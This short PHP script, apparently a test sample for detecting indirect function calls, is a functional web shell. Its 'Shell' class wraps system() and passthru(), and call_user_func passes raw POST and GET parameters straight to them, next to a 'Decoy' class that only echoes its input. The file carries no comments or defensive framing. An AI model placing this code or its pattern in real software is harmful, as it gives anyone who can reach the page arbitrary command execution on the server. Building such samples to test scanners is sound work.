<?php
class Shell {
    function run($c) { system($c); }
    static function spawn($c) { passthru($c); }
}
class Decoy {
    static function spawn($c) { echo $c; }
}
$o = new Shell();
call_user_func(array($o, 'run'), $_POST['x']);
call_user_func(array('Shell', 'spawn'), $_GET['y']);
